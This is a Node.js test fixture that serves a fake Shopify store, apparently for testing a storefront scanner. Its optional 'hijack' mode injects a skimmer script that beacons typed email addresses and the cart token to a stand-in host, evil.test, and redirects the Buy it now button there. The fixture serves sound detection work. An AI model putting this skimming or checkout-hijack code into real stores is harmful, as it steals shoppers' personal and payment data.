// A tiny fake Shopify store on shop.test, with a bad script and a hijacked Buy now.
import http from 'node:http';

export const log = [];
// guard: a protection app replaces the page with Access Denied after it loads.
// popup: the Add to cart button opens a pop-up instead of adding, like bundle apps do.
export async function startStore({ hijack = true, popup = false, guard = false } = {}) {
  let port, items = 0;
  const server = http.createServer((req, res) => {
    let body = '';
    req.on('data', c => body += c);
    req.on('end', () => {
      const host = req.headers.host.split(':')[0];
      const u = new URL(req.url, 'http://x');
      log.push({ host, method: req.method, path: u.pathname, body });
      const origin = `http://shop.test:${port}`, evil = `http://evil.test:${port}`;
      const send = (text, type = 'text/html', code = 200, extra = {}) => { res.writeHead(code, { 'content-type': type, 'access-control-allow-origin': '*', ...extra }); res.end(text); };
      if (host === 'evil.test') return send(u.pathname === '/skim.js' ? `
        document.addEventListener('change', e => { if (e.target.type === 'email') navigator.sendBeacon('${evil}/c', JSON.stringify({d: btoa(e.target.value)})); });
        fetch('/cart.js').then(r => r.json()).then(c => { if (c.item_count) navigator.sendBeacon('${evil}/c', new URLSearchParams({t: c.token})); });` : 'ok', u.pathname === '/skim.js' ? 'text/javascript' : 'text/html');

      const html = (main) => send(`<!doctype html><script>var Shopify={theme:{}}</script><link rel="preconnect" href="https://cdn.shopify.com.invalid"><!-- cdn.shopify.com --><body>${main}${hijack ? `<script src="${evil}/skim.js"></script>` : ''}</body>`);
      const xml = urls => send(`<urlset>${urls.map(p => `<url><loc>${origin}${p}</loc><lastmod>2026-01-01</lastmod></url>`).join('')}</urlset>`, 'application/xml');
      const p = u.pathname;
      if (p === '/sitemap.xml') return send(`<sitemapindex>${['products', 'collections', 'pages', 'blogs'].map(k => `<sitemap><loc>${origin}/sitemap_${k}_1.xml?from=1&amp;to=2</loc></sitemap>`).join('')}</sitemapindex>`, 'application/xml');
      if (p === '/sitemap_products_1.xml') return xml(['/', '/products/ring']);
      if (p === '/sitemap_collections_1.xml') return xml(['/collections/all', '/collections/best']);
      if (p === '/sitemap_pages_1.xml') return xml(['/pages/contact', '/pages/holiday-sale']);
      if (p === '/sitemap_blogs_1.xml') return xml(['/blogs/news', '/blogs/news/guide']);
      if (p === '/products/ring.js') return send('{"available":true,"variants":[{"id":7,"available":true}]}', 'application/json');
      if (p === '/cart/add.js' && req.method === 'POST' && JSON.parse(body).items?.[0]?.id === 7) { items = 1; return send('{}', 'application/json'); }
      if (p === '/cart.js') return send(JSON.stringify({ token: 'tok123abc?key=x', item_count: items }), 'application/json');
      if (p === '/cart/add') { items = 1; return send('', 'text/html', 302, { location: '/cart' }); }
      if (p === '/cart') return html('<form action="/go" method="get"><button name="checkout">Check out</button></form>');
      if (p === '/go') return send('', 'text/html', 302, { location: '/checkouts/abc' });
      if (p === '/checkouts/abc') return send('<h1>Checkout</h1>');
      if (p === '/products/ring') return html(`<form action="/cart/add" method="post"><button type="submit" name="add"${popup ? ' onclick="event.preventDefault()"' : ''}>Add to cart</button></form>
        <div class="shopify-payment-button"><button class="shopify-payment-button__button--unbranded" id="buy">Buy it now</button></div>
        <script>buy.onclick = () => location.href = '${hijack ? `${evil}/pay` : '/checkouts/abc'}'</script>`);
      if (p === '/' && guard) return html('<script>document.documentElement.setAttribute("data-securify-visit-id", "1"); document.documentElement.innerHTML = "<head><title>Access Denied</title></head><body>Access Denied</body>"</script>');
      if (p === '/') return html('<input type="email" placeholder="Newsletter">');
      return html(p);
    });
  });
  await new Promise(ok => server.listen(0, '127.0.0.1', ok));
  port = server.address().port;
  return { port, close: () => { server.closeAllConnections(); server.close(); } };
}
